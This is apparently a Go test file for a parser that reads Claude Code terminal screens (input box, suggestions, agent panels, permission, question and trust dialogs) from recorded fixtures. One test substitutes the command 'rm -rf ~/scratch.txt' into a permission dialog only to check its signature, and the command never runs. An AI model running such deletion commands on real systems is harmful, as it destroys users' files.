package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
)

// Screens under testdata/claude/screens: "2.1.286-*" were recorded from Claude
// Code 2.1.286 in tmux (capture-pane -p -e) with paths sanitised; "2.1.288-*"
// from Claude Code 2.1.288 the same way, "2.1.288-herdr-*" through herdr
// pane.read ansi, both 52 columns wide; "collie-*"
// come from collie's fixture corpus (MIT), captured through herdr pane.read
// ansi ("collie-2.1.278-*" from Claude Code 2.1.278). "2.1.333-*" come from
// Claude Code 2.1.333 with five background agents running, in tmux (200x50,
// capture-pane -p -e) and "2.1.333-herdr-*" through herdr pane.read ansi
// (120x40); "2.1.333-herdr-agents-panel-stale" is the bottom of a user's
// Herdr pane whose grid kept rows of earlier frames. "2.1.348-*" come from
// Claude Code 2.1.348 in tmux, 150 columns wide (capture-pane -p, with -e but
// for "-permission-read-titled"), paths sanitised; the rules and the footer's
// last words of "2.1.348-plan-approval", cut in its coloured capture, are
// completed from the plain one.
// "2.1.351-*" come from Claude Code 2.1.351 in tmux (capture-pane -p -e), its
// default fullscreen renderer but for "-plan-classic-tall", 100 columns wide, 46
// for "-narrow", or 80 in a pane of 8 to 14 rows for "-short" and "-cut-list"; the
// rows above the dialog are cut and the folder's path replaced, width for width.
// "2.1.336-idle-suggestion" and "-cut" are one suggestion of Claude Code
// 2.1.336 in tmux (capture-pane -p -e), 80 and 12 columns wide.
// "2.1.337-ask-wizard-quoted-wrapped-number" is written by hand with the rows
// and colors of a Claude Code 2.1.337 question read through herdr pane.read
// ansi (200 columns), its text replaced.
// "2.1.355-*" come from Claude Code 2.1.355 in tmux 3.6 (capture-pane -p -e,
// 100x30, TERM=tmux-256color), paths sanitised: "-trust-*" in folders it never
// trusted, "-light" with the theme light ("-light-ansi": light-ansi), which
// draws in grey what the dark themes draw faint. "2.1.355-idle-suggestion-light"
// is its after-turn screen with the box row a user's tmux capture showed for a
// suggestion (lamngockhuong/termote#1492), as no recording session got one.
func readScreen(t *testing.T, name string) agentScreen {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("testdata", "claude", "screens", name+".txt"))
	if err != nil {
		t.Fatal(err)
	}
	return readClaudeScreen(string(b))
}

func TestReadClaudeScreenInput(t *testing.T) {
	tests := []struct {
		screen, input, draft string
	}{
		{"2.1.286-idle-fresh", inputEmpty, ""}, // faint suggestion
		{"2.1.286-idle-after-turn", inputEmpty, ""},
		{"2.1.286-working", inputEmpty, ""},
		{"2.1.286-vim-normal", inputEmpty, ""},
		{"2.1.286-draft-short", inputDraft, "half typed draft"},
		{"2.1.286-paste-3lines", inputDraft, "line one $HOME `x` \"q\"; - second third tiếng Việt"},
		{"2.1.286-paste-30lines", inputDraft, "[Pasted text #1 +30 lines]"},
		{"collie-2.1.278-idle-ghost-suggestion--w82", inputEmpty, ""},
		{"collie-2.1.278-idle-labelled-top-border--w83", inputEmpty, ""},
		{"collie-2.1.278-statusline-rule-row--w82", inputEmpty, ""},
		{"collie-2.1.278-statusline-prompt-row--w82", inputEmpty, ""},
		{"collie-2.1.278-transcript-dialog-lookalike--w82", inputEmpty, ""},
		{"collie-2.1.278-working-queued-message--w82", inputEmpty, ""},
		// Working, the box still takes a message for the queue; once queued
		// it shows the hint to edit it, not a draft.
		{"2.1.310-working", inputEmpty, ""},
		{"2.1.310-working-draft", inputDraft, "second message while working"},
		{"2.1.310-working-queued", inputEmpty, ""},
		{"2.1.332-idle-suggestion", inputEmpty, ""},
		{"2.1.332-working-faint", inputEmpty, ""},
		{"collie-2.1.278-mode-bash--w82", inputDraft, "!ls -1 src | head -3"},
		// A light theme draws the example and the suggestion in grey, not
		// faint; typed text stays in the default colour, a command in its own.
		{"2.1.355-idle-fresh-light", inputEmpty, ""},
		{"2.1.355-idle-fresh-light-ansi", inputEmpty, ""},
		{"2.1.355-idle-suggestion-light", inputEmpty, ""},
		{"2.1.355-draft-light", inputDraft, "hello draft"},
		{"2.1.355-command-hint-light", inputDraft, "/compact"},
		// Background agents list under the statusline, past its allowance.
		{"2.1.333-done-background-agents-panel", inputEmpty, ""},
		{"2.1.333-herdr-working-agents-panel", inputEmpty, ""},
		// Rows of earlier frames over the box: no bottom border, the top one
		// cut by a label. Nothing on it can be read as the box.
		{"2.1.333-herdr-agents-panel-stale", inputNone, ""},
		// The popup is taller than the statusline allowance: not ready either way.
		{"collie-2.1.278-popup-slash-all--w82", inputNone, ""},
		// A typed command whose popup, taller than that allowance, points at
		// the same command: Enter runs it, so the box takes it.
		{"2.1.332-popup-slash-exit", inputDraft, "/exit"},
		{"collie-2.1.278-draft-long-wrapped--w40", inputDraft, "please read the README file and the notes under docs, then tell me in three short bullet points what this lab project contains, without changing any file at all"},
		// Dialogs and menus have no input box.
		{"2.1.286-permission-bash", inputNone, ""},
		{"2.1.286-ask-single", inputNone, ""},
		{"2.1.286-ask-wizard-submit", inputNone, ""},
		// "Submit answers" and "Chat about this" go back to the input box.
		{"2.1.286-ask-wizard-after-submit", inputEmpty, ""},
		{"2.1.286-ask-wizard-submit-esc", inputEmpty, ""},
		{"2.1.286-ask-chat-after", inputEmpty, ""},
		{"2.1.286-trust-unnumbered", inputNone, ""},
		{"collie-2.1.278-menu-model-picker--w82", inputNone, ""},
		{"collie-2.1.278-plan-approval--w82", inputNone, ""},
	}
	for _, tt := range tests {
		t.Run(tt.screen, func(t *testing.T) {
			sc := readScreen(t, tt.screen)
			if sc.input != tt.input || sc.draft != tt.draft {
				t.Errorf("input=%q draft=%q, want %q %q", sc.input, sc.draft, tt.input, tt.draft)
			}
		})
	}
}

// TestAgentsPanelTop: only a blank row, "● main" and agent rows to the
// bottom are the background agents list; anything else under the box keeps
// the statusline's allowance.
func TestAgentsPanelTop(t *testing.T) {
	box := []string{strings.Repeat("─", 40), "❯ ", strings.Repeat("─", 40), "  status", "  -- INSERT -- · 5 shells"}
	agent := "  ◯ general-purpose  Sleep 240 seconds · since 6:28 AM"
	tests := []struct {
		name string
		rows []string
		want int // rows kept above the list; -1: all of them
	}{
		{"list", []string{"", "  ● main", agent, agent}, len(box)},
		{"trailing blank rows", []string{"", "  ● main", agent, "", ""}, len(box)},
		{"no agent row", []string{"", "  ● main"}, -1},
		{"no blank row above", []string{"  ● main", agent}, -1},
		{"another main row", []string{"", "  ● main  8  7m) wk 86%", agent}, -1},
		{"a row of an earlier frame", []string{"", "  ● main", agent, "        build test binary   11m 21s"}, -1},
		{"an option under the agents", []string{"", "  ● main", agent, "❯ 1. Yes"}, -1},
		{"agent rows alone", []string{"", agent, agent}, -1},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			rows := append(append([]string{}, box...), tt.rows...)
			lines := parseScreen(strings.Join(rows, "\n"))
			want := tt.want
			if want < 0 {
				want = len(lines)
			}
			if got := agentsPanelTop(lines); got != want {
				t.Errorf("agentsPanelTop = %d, want %d", got, want)
			}
		})
	}
	// Past the statusline's allowance, the box reads only with the list.
	many := append(append([]string{}, box...), "", "  ● main")
	for range 12 {
		many = append(many, agent)
	}
	if sc := readClaudeScreen(strings.Join(many, "\n")); sc.input != inputEmpty {
		t.Errorf("twelve agents: input = %q, want empty", sc.input)
	}
	many[len(many)-1] = "        an earlier frame's row"
	if sc := readClaudeScreen(strings.Join(many, "\n")); sc.input != inputNone {
		t.Errorf("a stray row under the agents: input = %q, want none", sc.input)
	}
}

// TestReadClaudeScreenSuggestion: the message Claude Code proposes once a
// turn ends is faint text in the empty box. "2.1.332-*" are the 2.1.286
// after-turn, 2.1.330 working and done-background screens with the box row as 2.1.332 draws a
// suggestion (read through herdr pane.read ansi).
func TestReadClaudeScreenSuggestion(t *testing.T) {
	tests := []struct{ screen, want string }{
		{"2.1.332-idle-suggestion", "Run the tests again"},
		// Faint text while the turn works is a hint, not a suggestion.
		{"2.1.332-working-faint", ""},
		// A fresh session's example is a tip.
		{"2.1.286-idle-fresh", ""},
		{"collie-2.1.278-idle-ghost-suggestion--w82", ""},
		{"2.1.286-idle-after-turn", ""},
		{"2.1.286-draft-short", ""},
		{"2.1.310-working-queued", ""},
		// The turn is done with a shell left running: the suggestion shows.
		{"2.1.332-done-background-suggestion", "Check the server log"},
		{"2.1.336-idle-suggestion", "commit this"},
		// Too narrow a pane: only its start, which is shown, flagged as cut.
		{"2.1.336-idle-suggestion-cut", "commit th…"},
		// A light theme's grey, as faint text in a dark one.
		{"2.1.355-idle-suggestion-light", "Approve Q2, commit CHANGELOG.md on this branch"},
		{"2.1.355-idle-fresh-light", ""},
		{"2.1.355-idle-fresh-light-ansi", ""},
		{"2.1.355-draft-light", ""},
	}
	for _, tt := range tests {
		t.Run(tt.screen, func(t *testing.T) {
			sc := readScreen(t, tt.screen)
			if sc.input != inputEmpty && tt.want != "" {
				t.Fatalf("input=%q, want empty", sc.input)
			}
			if sc.suggestion != tt.want {
				t.Errorf("suggestion=%q, want %q", sc.suggestion, tt.want)
			}
			if cut := strings.HasSuffix(tt.screen, "-cut"); sc.suggestionCut != cut {
				t.Errorf("suggestionCut=%v, want %v", sc.suggestionCut, cut)
			}
		})
	}
}

// TestSuggestionCut: cut only with "…" at the box's right edge, measured in
// columns (a wide rune takes two, a combining mark none).
func TestSuggestionCut(t *testing.T) {
	border := strings.Repeat("─", 12)
	tests := []struct {
		row  string
		want bool
	}{
		{"❯ commit th…", true},
		{"❯ commit th… ", true},
		// One column short of the edge still counts: the row may keep one
		{"❯ commit t…", true},
		{"❯ commit…", false},     // ends in "…" well short of the edge
		{"❯ commit this", false}, // fits
		{"❯ 日本語の…", true},        // four wide runes: 11 columns
		{"❯ 日本…", false},
		{"❯ ééééé…", false}, // marks take no column
	}
	for _, tt := range tests {
		if got := suggestionCut(tt.row, border); got != tt.want {
			t.Errorf("suggestionCut(%q) = %v, want %v", tt.row, got, tt.want)
		}
	}
}

func labels(p *AgentPrompt) string {
	var out []string
	for _, o := range p.Options {
		out = append(out, strings.Join([]string{itoaInt(o.Index), o.Label}, ". "))
	}
	return strings.Join(out, " | ")
}

func itoaInt(n int) string { return string(rune('0' + n)) }

func TestReadClaudeScreenDialogs(t *testing.T) {
	tests := []struct {
		screen, kind, title, options string
		bodyHas                      string
	}{
		{"2.1.286-permission-bash", "permission", "Bash command",
			"1. Yes | 2. Yes, and always allow access to /tmp/lab | 3. No", "touch scratch-one.txt"},
		{"2.1.345-permission-powershell", "permission", "PowerShell command",
			"1. Yes | 2. Yes, and don’t ask again for: termote status * | 3. No", "touch scratch-one.txt"},
		{"2.1.286-permission-write", "permission", "Create file", "1. Yes | 2. Yes, and switch to accept edits (auto-approve file edits and common file commands) for this | 3. No", "Do you want to create hello.txt?"},
		{"collie-claude--permission-edit", "permission", "Create file", "1. Yes | 2. Yes, allow all edits during this session (shift+tab) | 3. No", "1 hello"},
		// 52 columns: Claude Code draws "3. No" over the last row of the
		// path above it, whose end is left on the row ("3. Nooject").
		{"2.1.288-permission-overlap", "permission", "Bash command", "1. Yes | 2. Yes, and always allow access to | 3. No", "echo a"},
		{"2.1.288-herdr-permission-overlap", "permission", "Bash command", "1. Yes | 2. Yes, and always allow access to | 3. No", "echo a"},
		// "Type something" needs the terminal; "Chat about this" is one key.
		{"2.1.286-ask-single", "select", "Theme", "1. Red | 2. Green | 3. Blue | 5. Chat about this", "Which color theme do you prefer?"},
		// 47 columns: the footer wraps onto two rows.
		{"2.1.286-ask-single-narrow", "select", "Color", "1. Red | 2. Blue | 4. Chat about this", "Which color do you prefer?"},
		{"collie-claude--select-menu", "select", "Color Theme", "1. Red | 2. Green | 3. Blue | 5. Chat about this", "Which color theme should the dashboard use?"},
		// A wizard, one tab at a time: the question is the title.
		{"2.1.286-ask-wizard", "select", "What size do you want?", "1. Small | 2. Large | 4. Chat about this", ""},
		{"2.1.286-ask-wizard-tab2", "select", "Which drink do you prefer?", "1. Tea | 2. Coffee | 4. Chat about this", ""},
		// Back on an answered tab, the earlier pick is marked.
		{"2.1.286-ask-wizard-back", "select", "What size would you like?", "1. Small | 2. Large ✔ | 4. Chat about this", ""},
		// The Submit tab, drawn without a footer.
		{"2.1.286-ask-wizard-submit", "select", "Review your answers", "1. Submit answers | 2. Cancel", "→ Coffee"},
		// Options with previews: the preview on the right of each option row
		// is not part of it; "Chat about this" there has no number.
		{"2.1.286-ask-preview", "select", "Layout", "1. Stacked | 2. Row", "Which button layout suits a phone prompt card?"},
		{"2.1.286-ask-preview-pointer-2", "select", "Layout", "1. Stacked | 2. Row", ""},
		{"2.1.286-ask-wizard-preview", "select", "Which button layout suits your card?", "1. Stacked | 2. Row", ""},
		{"2.1.286-ask-wizard-preview-next", "select", "Which theme do you prefer?", "1. Light | 2. Dark | 4. Chat about this", ""},
		// "⚠ You have not answered all questions" is part of the review.
		{"2.1.286-ask-wizard-submit-partial", "select", "Review your answers", "1. Submit answers | 2. Cancel", "You have not answered all questions"},
		// multiSelect: each digit toggles one option; "Type something" needs the terminal.
		{"2.1.286-ask-multi", "multiselect", "Which toppings do you want?", "1. Cheese | 2. Ham | 3. Olives | 5. Chat about this", ""},
		{"2.1.286-ask-wizard-multi-tab", "multiselect", "What extras would you like?", "1. Sugar | 2. Milk | 4. Chat about this", ""},
		{"2.1.286-ask-wizard-multi-open", "multiselect", "Which extras would you like?", "1. Sugar | 2. Milk | 4. Chat about this", ""},
		{"2.1.286-ask-wizard-multi-toggled", "multiselect", "Which extras would you like?", "1. Sugar | 2. Milk | 4. Chat about this", ""},
		// The pointer on the free-text option: a digit would be typed into it.
		{"2.1.286-ask-wizard-multi-cursor-free-text", "unsupported", "Which extras would you like?", "", ""},
		{"2.1.286-ask-wizard-multi-typed", "unsupported", "Which extras would you like?", "", ""},
		// Claude Code 2.1.337 draws a faint "│" before each row of the
		// question; an option's detail wrapped to start with "403." is still
		// that detail, not option 403.
		{"2.1.337-ask-wizard-quoted-wrapped-number", "select",
			"The review has two points; the first one is open. After a 409 the form reloads, the reload answers 403 and the page shows \"no access\", then it leaves for the",
			"1. Read the account first (Recommended) | 2. Ask the reviewer first | 3. Keep the redirect | 5. Chat about this", "start page. Which way should the save recover?"},
		{"collie-claude--wizard-multiselect-q1", "multiselect", "Which toppings would you like on your pizza?", "1. Pepperoni | 2. Mushrooms | 3. Bell peppers | 4. Extra cheese | 6. Chat about this", ""},
		// 2.1.339: "Ask" then the tabs, the tab open in reverse video; one
		// question is headed "Ask · <header>". "Chat about this" is gone and
		// the free-text option reads "Type something else".
		{"2.1.339-ask-wizard", "select", "Which size do you want?", "1. Small | 2. Large", ""},
		{"2.1.339-ask-wizard-back", "select", "Which size do you want?", "1. Small | 2. Large ✔", ""},
		{"2.1.339-ask-wizard-multi-tab", "multiselect", "Which toppings?", "1. Cheese | 2. Ham", ""},
		{"2.1.339-ask-wizard-multi-toggled", "multiselect", "Which toppings?", "1. Cheese | 2. Ham", ""},
		// The Submit tab now has a footer.
		{"2.1.339-ask-wizard-submit", "select", "", "1. Submit answers | 2. Cancel", "Toppings:  Cheese"},
		{"2.1.339-ask-single", "select", "Color", "1. Red | 2. Blue", "Which color?"},
		// A single multiSelect question: digits toggle, "next" goes through
		// its own Submit row, the pointer on it or not.
		{"2.1.339-ask-multi-single", "multiselect", "Pets", "1. Cat | 2. Dog", "Which pets?"},
		{"2.1.339-ask-multi-single-toggled", "multiselect", "Pets", "1. Cat | 2. Dog", "Which pets?"},
		{"2.1.339-ask-multi-single-submit-row", "multiselect", "Pets", "1. Cat | 2. Dog", "Which pets?"},
		// Read by herdr-core: a question long enough to wrap, its rows
		// behind a faint "│".
		// 2.1.341 writes the footer in lower case; a narrow pane keeps only
		// its last hints.
		{"2.1.341-ask-wizard", "select", "Which size do you want?", "1. Small | 2. Large", ""},
		{"2.1.341-ask-wizard-tab2", "select", "What would you like to drink?", "1. Tea | 2. Coffee", ""},
		{"2.1.341-ask-wizard-submit", "select", "", "1. Submit answers | 2. Cancel", "Drink:  Not answered"},
		{"2.1.341-ask-wizard-narrow", "select", "Which size do you want?", "1. Small | 2. Large", ""},
		{"2.1.339-hc-ask-wizard-quoted", "select", "`machine update` mặc định nên đưa machine lên version nào? Nếu machine lên bản mới hơn máy local và API thay đổi, máy local sẽ không kết nối tới machine đó được cho đến khi local cũng được",
			"1. Bản mới nhất (Recommended) | 2. Bằng bản local", "update."},
		// One question read by herdr-core, its body of several paragraphs
		// behind a faint "│", the free-text option under options with details.
		{"2.1.339-hc-ask-single-quoted", "select", "Start agent",
			"1. Yes, start it | 2. Use a worktree | 3. Don't start", "\n\n\"/ak-brainstorm Add search to Settings."},
		// The folder trust dialog: unnumbered options, picked with the arrows.
		{"2.1.286-trust-unnumbered", "trust", "Accessing workspace:", "1. No, exit | 2. Yes, I trust this folder", "Quick safety check"},
		{"2.1.332-trust-folder", "trust", "Accessing workspace:", "1. No, exit | 2. Yes, I trust this folder", "/home/user/demo"},
		{"2.1.332-trust-folder-pointer-2", "trust", "Accessing workspace:", "1. No, exit | 2. Yes, I trust this folder", "Quick safety check"},
		// 2.1.341 writes its footer in lower case.
		{"2.1.341-trust-folder", "trust", "Accessing workspace:", "1. No, exit | 2. Yes, I trust this folder", `C:\work\demo`},
		// In a folder of a repository: trusting takes the whole repository.
		{"2.1.341-trust-repository", "trust", "Accessing workspace:", "1. No, exit | 2. Yes, I trust this folder and its repository", "This folder is part of the repository at:"},
		// 2.1.355 heads it "Trust this folder?", in a folder of a repository
		// "Trust this repository?", with options of its own.
		{"2.1.355-trust-folder", "trust", "Trust this folder?", "1. No, exit | 2. Yes, I trust this folder", "/home/user/demo"},
		{"2.1.355-trust-folder-pointer-2", "trust", "Trust this folder?", "1. No, exit | 2. Yes, I trust this folder", "Files here can run code without asking."},
		{"2.1.355-trust-repository", "trust", "Trust this repository?", "1. No, exit | 2. Yes, I trust this repository", "/home/user/demo"},
		// 2.1.358 asks at start whether CLAUDE.md may import files from
		// outside the folder: a read-only card, allowing them is the user's
		// call in the terminal.
		{"2.1.358-external-imports", "unsupported", "Allow external CLAUDE.md file imports?", "", "/home/user/kits/project/rules/primary-workflow.md"},
	}
	for _, tt := range tests {
		t.Run(tt.screen, func(t *testing.T) {
			sc := readScreen(t, tt.screen)
			p := sc.prompt
			if p == nil || sc.sig == "" {
				t.Fatalf("no dialog: %+v", sc)
			}
			if p.Kind != tt.kind || (tt.title != "" && p.Title != tt.title) || labels(p) != tt.options || !strings.Contains(p.Body, tt.bodyHas) {
				t.Errorf("got kind=%q title=%q options=%q body=%q", p.Kind, p.Title, labels(p), p.Body)
			}
		})
	}
	// The tab row becomes the steps, the tab open marked.
	steps := func(p *AgentPrompt) string {
		var out []string
		for _, s := range p.Steps {
			mark := "☐"
			if s.Answered {
				mark = "☒"
			}
			if s.Current {
				mark = "[" + mark + "]"
			}
			out = append(out, mark+s.Label)
		}
		return strings.Join(out, " ")
	}
	for name, want := range map[string]string{
		"2.1.286-ask-wizard":                   "[☐]Size ☐Drink ☐Submit",
		"2.1.286-ask-wizard-tab2":              "☒Size [☐]Drink ☐Submit",
		"2.1.286-ask-wizard-back":              "[☒]Size ☐Drink ☐Submit",
		"2.1.286-ask-wizard-submit":            "☒Size ☒Drink [☐]Submit",
		"2.1.286-ask-wizard-multi-tab":         "☒Size ☒Drink [☐]Extras ☐Submit",
		"collie-claude--wizard-multiselect-q1": "[☐]Toppings ☐Crust ☐Submit",
		"2.1.286-ask-wizard-mixed":             "[☐]Size ☐Extras ☐Drink ☐Submit",
		"2.1.286-ask-wizard-after-multi":       "☐Size ☒Extras [☐]Drink ☐Submit",
		// Leaving a multiSelect tab with nothing ticked does not answer it.
		"2.1.286-ask-wizard-skip-multi":    "☐Size ☐Extras [☐]Drink ☐Submit",
		"2.1.286-ask-single":               "",
		"2.1.339-ask-wizard":               "[☐]Size ☐Toppings ☐Submit",
		"2.1.339-ask-wizard-multi-tab":     "☒Size [☐]Toppings ☐Submit",
		"2.1.339-ask-wizard-multi-toggled": "☒Size [☒]Toppings ☐Submit",
		"2.1.339-ask-wizard-submit":        "☒Size ☒Toppings [☐]Submit",
		"2.1.339-ask-wizard-back":          "[☒]Size ☒Toppings ☐Submit",
		"2.1.339-hc-ask-wizard-quoted":     "[☐]Version ☐Vị trí UI ☐Submit",
		"2.1.339-ask-single":               "",
		"2.1.341-ask-wizard":               "[☐]Size ☐Drink ☐Submit",
		"2.1.341-ask-wizard-tab2":          "☐Size [☐]Drink ☐Submit",
		"2.1.341-ask-wizard-submit":        "☐Size ☐Drink [☐]Submit",
		"2.1.341-ask-wizard-narrow":        "[☐]Size ☐Drink ☐Submit",
	} {
		if got := steps(readScreen(t, name).prompt); got != want {
			t.Errorf("%s steps = %q, want %q", name, got, want)
		}
	}
	// A question with previews is answered with the pointer, then Enter.
	for name, pointer := range map[string]int{"2.1.286-ask-preview": 1, "2.1.286-ask-preview-pointer-2": 2, "2.1.286-ask-wizard-preview-pointer-2": 2} {
		p := readScreen(t, name).prompt
		if !p.moveThenEnter || p.pointer != pointer || p.Options[0].Detail != "" || p.Options[1].Detail != "" {
			t.Errorf("%s: moveThenEnter=%v pointer=%d options=%+v", name, p.moveThenEnter, p.pointer, p.Options)
		}
	}
	if p := readScreen(t, "2.1.286-ask-single").prompt; p.moveThenEnter {
		t.Error("a question without previews is answered with its digit")
	}
	// An option described as "Notes: …" is not a preview.
	notes := strings.Replace(fixtureText(t, "2.1.286-ask-single"), "A calm, natural color theme", "Notes: a calm theme", 1)
	if p := readClaudeScreen(notes).prompt; p == nil || p.moveThenEnter || labels(p) != "1. Red | 2. Green | 3. Blue | 5. Chat about this" || p.Options[1].Detail != "Notes: a calm theme" {
		t.Errorf("Notes in a description = %+v", p)
	}
	// A wide character takes two columns but one rune: the label is cut at
	// the preview box, not at a column.
	if p := readClaudeScreen(strings.Replace(fixtureText(t, "2.1.286-ask-preview"), "153m Stacked", "153m 縦並び", 1)).prompt; p == nil || labels(p) != "1. 縦並び | 2. Row" {
		t.Errorf("wide label = %+v", p)
	}
	// A preview the footer does not announce is left to the terminal.
	quiet := strings.Replace(fixtureText(t, "2.1.286-ask-preview"), "n to add notes · ", "", 1)
	if quiet == fixtureText(t, "2.1.286-ask-preview") {
		t.Fatal("footer edit did not apply")
	}
	if p := readClaudeScreen(quiet).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("unannounced preview = %+v", p)
	}
	// Moving the pointer shows another preview: another screen.
	if readScreen(t, "2.1.286-ask-preview").sig == readScreen(t, "2.1.286-ask-preview-pointer-2").sig {
		t.Error("previews of two options have the same signature")
	}
	// A ticked option is checked, without its box in the label.
	checked := func(name string) string {
		var out []string
		for _, o := range readScreen(t, name).prompt.Options {
			if o.Checked {
				out = append(out, o.Label)
			}
		}
		return strings.Join(out, ",")
	}
	if got := checked("2.1.286-ask-wizard-multi-open"); got != "" {
		t.Errorf("untouched multiSelect checked = %q", got)
	}
	if got := checked("2.1.286-ask-wizard-multi-toggled"); got != "Milk" {
		t.Errorf("toggled multiSelect checked = %q", got)
	}
	if p := readScreen(t, "2.1.286-ask-wizard-multi-toggled").prompt; p.Options[0].Detail != "Add sugar" {
		t.Errorf("multiSelect detail = %q", p.Options[0].Detail)
	}
	// An option's description rows become its detail.
	p := readScreen(t, "2.1.286-ask-single").prompt
	if p.Options[0].Detail != "A warm, energetic color theme" {
		t.Errorf("detail = %q", p.Options[0].Detail)
	}
	if p := readScreen(t, "2.1.286-permission-bash").prompt; !strings.Contains(p.Options[1].Detail, "from this project") && !strings.Contains(p.Options[1].Label, "from this project") {
		t.Errorf("wrapped option lost: %+v", p.Options[1])
	}
}

func TestReadClaudeScreenUnknownIsNotADialog(t *testing.T) {
	// A menu whose footer has no "Esc to cancel", a dialog that ends on a
	// path row: none is answered, and none has an input box.
	for _, name := range []string{"collie-2.1.278-menu-model-picker--w82", "collie-2.1.278-plan-approval--w82", "collie-2.1.278-permission-webfetch--w82"} {
		sc := readScreen(t, name)
		if sc.input != inputNone || (sc.prompt != nil && sc.prompt.Kind != "unsupported") {
			t.Errorf("%s: input=%q prompt=%+v", name, sc.input, sc.prompt)
		}
	}
	for _, s := range []string{"", "\n\n", "plain shell $ ls\n", "Esc to cancel"} {
		if sc := readClaudeScreen(s); sc.input != inputNone || sc.prompt != nil {
			t.Errorf("%q = %+v", s, sc)
		}
	}
}

func TestDialogSignature(t *testing.T) {
	b, _ := os.ReadFile("testdata/claude/screens/2.1.286-permission-bash.txt")
	a := readClaudeScreen(string(b))
	// The pointer moving is the same dialog.
	moved := strings.Replace(string(b), "❯", " ", 1)
	moved = strings.Replace(moved, "  2. Yes", "❯ 2. Yes", 1)
	if readClaudeScreen(moved).sig != a.sig {
		t.Error("pointer move changed the signature")
	}
	other := strings.Replace(string(b), "touch scratch-one.txt", "rm -rf ~/scratch.txt", -1)
	if readClaudeScreen(other).sig == a.sig {
		t.Error("another command has the same signature")
	}
}

func TestDialogDetailWrappedToANumber(t *testing.T) {
	p := readScreen(t, "2.1.337-ask-wizard-quoted-wrapped-number").prompt
	if p == nil || len(p.Options) == 0 {
		t.Fatalf("no options: %+v", p)
	}
	if d := p.Options[0].Detail; !strings.HasSuffix(d, "so it never gets a 403. This also covers the second point.") {
		t.Errorf("detail = %q", d)
	}
	if p.Body != "start page. Which way should the save recover?" {
		t.Errorf("body = %q", p.Body)
	}
	// A "│" drawn solid is the question's own text, kept.
	solid := strings.ReplaceAll(fixtureText(t, "2.1.337-ask-wizard-quoted-wrapped-number"), "\x1b[2m│", "│")
	if p := readClaudeScreen(solid).prompt; p == nil || !strings.HasPrefix(p.Title, "│ The review") {
		t.Errorf("solid bar: %+v", p)
	}
}

func TestDialogSignatureHasTheOpenTab(t *testing.T) {
	// Two tabs that read the same are told apart by the tab open.
	rule := strings.Repeat("─", 40)
	tab := func(row string) string {
		return rule + "\n" + row + "\nPick one?\n❯ 1. A\n  2. B\nEnter to select · Tab/Arrow keys to navigate · Esc to cancel\n"
	}
	on := "\x1b[48;5;153m"
	off := "\x1b[49m"
	a := readClaudeScreen(tab("←  " + on + "☐ Q" + off + "  ☐ Q  ✔ Submit  →"))
	b := readClaudeScreen(tab("←  ☐ Q  " + on + "☐ Q" + off + "  ✔ Submit  →"))
	if a.prompt == nil || a.prompt.Kind != "select" || b.prompt == nil || a.sig == b.sig {
		t.Errorf("a=%+v b=%+v", a.prompt, b.prompt)
	}
	// Without a tab drawn open the tab to answer is unknown.
	if p := readClaudeScreen(tab("←  ☐ Q  ☐ Q  ✔ Submit  →")).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("no open tab = %+v", p)
	}
	// A tab row cut or wrapped by a narrow pane is not read.
	if p := readClaudeScreen(tab("←  ☒ Size  ☐ Milk\n" + on + "☐ Q" + off + "  ✔ Submit  →")).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("wrapped tab row = %+v", p)
	}
	if p := readClaudeScreen(tab("←  " + on + "☐ Q" + off + "  ☐ Q  ✔ Sub")).prompt; p != nil && p.Kind != "unsupported" {
		t.Errorf("cut tab row = %+v", p)
	}
	// Text typed into the free-text option replaces "Type something"; with
	// the pointer moved off it, it is an option of the tab, ticked, that its
	// digit toggles.
	typed := fixtureText(t, "2.1.286-ask-wizard-multi-typed")
	typedAway := strings.Replace(strings.Replace(typed, "\x1b[38;5;153m❯\x1b[39m \x1b[38;5;246m3.", "  \x1b[38;5;246m3.", 1), "  \x1b[38;5;246m1.", "❯ \x1b[38;5;246m1.", 1)
	if typedAway == typed {
		t.Fatal("pointer move did not apply")
	}
	if p := readClaudeScreen(typedAway).prompt; p == nil || p.Kind != "multiselect" || labels(p) != "1. Sugar | 2. Milk | 3. 2 | 4. Chat about this" || !p.Options[2].Checked || p.FreeText != nil {
		t.Errorf("typed text, pointer away = %+v", p)
	}
	// A single-choice option that starts with a box is not a multiSelect.
	if p := readClaudeScreen(tab("←  " + on + "☐ Q" + off + "  ✔ Submit  →")).prompt; p == nil || p.Kind != "select" {
		t.Errorf("plain tab = %+v", p)
	}
	boxed := readClaudeScreen(rule + "\n←  " + on + "☐ Q" + off + "  ✔ Submit  →\nDone?\n❯ 1. [x] Done\n  2. Not yet\n  3. Type something.\nEnter to select · Esc to cancel\n").prompt
	if boxed == nil || boxed.Kind != "select" {
		t.Errorf("one boxed label = %+v", boxed)
	}
	// multiSelect without its tab row is not answered.
	if p := readClaudeScreen(rule + "\n☐ Q\nPick some?\n❯ 1. [ ] A\n  2. [ ] B\nEnter to select · Esc to cancel\n").prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("multiSelect without tabs = %+v", p)
	}
	// Two tabs drawn open is not a screen to answer either.
	if p := readClaudeScreen(tab("←  " + on + "☐ Q  ☐ Q" + off + "  ✔ Submit  →")).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("two open tabs = %+v", p)
	}
}

func TestSubmitTabLookalikes(t *testing.T) {
	b, err := os.ReadFile(filepath.Join("testdata", "claude", "screens", "2.1.286-ask-wizard-submit.txt"))
	if err != nil {
		t.Fatal(err)
	}
	submit := string(b)
	if sc := readClaudeScreen(submit); sc.prompt == nil || sc.sig == "" {
		t.Fatalf("fixture not read: %+v", sc)
	}
	tests := map[string]string{
		// A row of another kind below the options: not at the bottom.
		"row below the options": submit + "\n  some output\n",
		// The tab row with a question tab open: a question tab has a footer.
		"question tab open": strings.Replace(submit, "\x1b[38;5;16m\x1b[48;5;153m ✔ Submit", " ✔ Submit", 1),
		// No rule above the tab row.
		"no top edge": strings.Replace(submit, "────", "    ", -1),
		// A rule between the tab row and the options.
		"rule inside": strings.Replace(submit, "Ready to submit your answers?", strings.Repeat("─", 40), 1),
		// A row that only looks like the tab row: a message drawn on a
		// background, Submit its only "tab".
